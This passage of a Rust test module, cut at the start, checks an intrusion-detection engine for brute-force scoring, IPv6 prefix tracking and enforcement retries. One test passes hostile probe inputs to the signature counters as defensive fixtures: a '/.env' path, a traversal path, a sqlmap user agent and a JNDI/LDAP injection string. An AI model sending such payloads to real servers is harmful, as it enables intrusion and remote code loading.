        // 401 and 429 do not feed the scan counter.
        for t in 0..40 {
            let ev = http_event(
                "203.0.113.110",
                &format!("/auth{t}"),
                if t % 2 == 0 { 401 } else { 429 },
            );
            assert_eq!(detector.evaluate(&ev, t).score, 0);
        }
    }

    #[test]
    fn prefix_bruteforce_fires_on_distributed_failures_in_one_subnet() {
        let cfg = Config::default();
        let mut detector = Detector::new(&cfg);
        let mut last = Finding::default();
        for i in 1..=10u64 {
            last = detector.evaluate(&event(&format!("203.0.113.{i}")), i);
            if i < 10 {
                assert!(!last.rules.iter().any(|r| r == "prefix_bruteforce"));
            }
        }
        assert!(last.rules.iter().any(|r| r == "prefix_bruteforce"));
        assert_eq!(last.score, 60);
    }

    #[test]
    fn distributed_bruteforce_fires_on_username_spray_across_prefixes() {
        let cfg = Config::default();
        let mut detector = Detector::new(&cfg);
        let mut last = Finding::default();
        for i in 1..=10u64 {
            let mut ev = event(&format!("10.{i}.0.1"));
            ev.user = Some(BoundedStr::new("root"));
            last = detector.evaluate(&ev, i);
            if i < 10 {
                assert!(!last.rules.iter().any(|r| r == "distributed_bruteforce"));
            }
        }
        assert!(last.rules.iter().any(|r| r == "distributed_bruteforce"));
        // Distinct usernames across prefixes are not a spray.
        let mut detector = Detector::new(&cfg);
        for i in 1..=10u64 {
            let mut ev = event(&format!("10.{i}.0.1"));
            ev.user = Some(BoundedStr::new(format!("user{i}")));
            let finding = detector.evaluate(&ev, i);
            assert!(!finding.rules.iter().any(|r| r == "distributed_bruteforce"));
        }
    }

    #[test]
    fn ipv6_rotation_within_a_prefix_shares_counters() {
        let cfg = Config::default();
        let mut detector = Detector::new(&cfg);
        let mut policy = Policy::new(&cfg);
        for i in 1..=4u64 {
            let finding = detector.evaluate(&event(&format!("2001:db8::{i}")), i);
            assert_eq!(finding.score, 0);
        }
        let fifth = event("2001:db8::5");
        let finding = detector.evaluate(&fifth, 5);
        assert!(finding.rules.iter().any(|r| r == "ssh_bruteforce"));
        assert_eq!(detector.source_count(), 1, "one shared /64 entry");
        // The decision targets the event's own address, not the prefix.
        let decision = policy.decide(&fifth, &finding, 5);
        assert_eq!(decision.action, ActionKind::WouldBlock);
        assert_eq!(decision.target, Some("2001:db8::5".parse().unwrap()));
        // A different /64 is tracked separately.
        assert_eq!(detector.evaluate(&event("2001:db8:0:1::1"), 6).score, 0);
        assert_eq!(detector.source_count(), 2);
    }

    #[test]
    fn unverified_events_of_every_kind_leave_no_state() {
        let cfg = Config::default();
        let mut detector = Detector::new(&cfg);
        let kinds = [
            EventKind::AuthFail,
            EventKind::AuthOk,
            EventKind::Request,
            EventKind::Scan,
            EventKind::Probe,
            EventKind::HoneypotTouch,
            EventKind::OutboundHit,
        ];
        let mut seed = 0x5eed_1234u32;
        for n in 0..100_000u64 {
            seed = seed.wrapping_mul(1_664_525).wrapping_add(1_013_904_223);
            let mut ev = Event::new(
                "unverified",
                Service::Ssh,
                kinds[(seed as usize >> 4) % kinds.len()],
                Some(IpAddr::V4(seed.into())),
            );
            ev.verified_src = false;
            ev.user = Some(BoundedStr::new("root"));
            ev.dst_port = Some((seed >> 8) as u16);
            if seed & 2 == 0 {
                ev.http = Some(HttpMeta {
                    path: BoundedStr::new(format!("/p{n}")),
                    status: 404,
                    ..Default::default()
                });
            }
            detector.evaluate(&ev, n / 100);
        }
        assert_eq!(detector.source_count(), 0);
        assert_eq!(detector.prefix_count(), 0);
        assert_eq!(detector.tracked_user_count(), 0);
    }

    #[test]
    fn counters_track_evictions_capacity_and_signature_categories() {
        let mut cfg = Config::default();
        cfg.policy.max_sources = 2;
        let mut detector = Detector::new(&cfg);
        detector.evaluate(&http_event("203.0.113.1", "/.env", 404), 0);
        detector.evaluate(&http_event("203.0.113.2", "/x/..%2f", 404), 0);
        let refused = detector.evaluate(&event("203.0.113.3"), 1);
        assert!(refused.rules.iter().any(|r| r == "detection_capacity"));
        let mut ua = http_event("203.0.113.4", "/index.html", 200);
        ua.http.as_mut().unwrap().user_agent = BoundedStr::new("sqlmap/1.7");
        detector.evaluate(&ua, 1);
        detector.evaluate(&http_event("203.0.113.5", "/q?x=${jndi:ldap://e}", 404), 1);
        let counters = detector.counters();
        assert_eq!(counters.exploit_path_signature_hits, 1);
        assert_eq!(counters.traversal_signature_hits, 1);
        assert_eq!(counters.scanner_user_agent_hits, 1);
        assert_eq!(counters.jndi_signature_hits, 1);
        assert!(counters.capacity_refusals >= 2);
        assert_eq!(counters.evictions, 0);

        let mut cfg = Config::default();
        cfg.policy.max_sources = 1;
        let mut detector = Detector::new(&cfg);
        detector.evaluate(&event("203.0.113.6"), 0);
        detector.evaluate(&event("203.0.113.7"), 1);
        assert_eq!(detector.counters().evictions, 1);
    }

    #[test]
    fn failed_enforcement_is_retried_without_false_escalation() {
        let cfg = Config {
            mode: Mode::Enforce,
            ..Default::default()
        };
        let mut policy = Policy::new(&cfg);
        let ev = event("192.0.2.55");
        let finding = Finding {
            score: 100,
            rules: vec![],
            risk: 0,
        };
        let first = policy.decide(&ev, &finding, 0);
        assert_eq!(first.ttl_secs, 600);
        policy.enforcement_failed(ev.src.unwrap(), first.proposal_id.unwrap());
        let retry = policy.decide(&ev, &finding, 1);
        assert_eq!(retry.action, ActionKind::Block);
        assert_eq!(retry.ttl_secs, 600);
    }
}
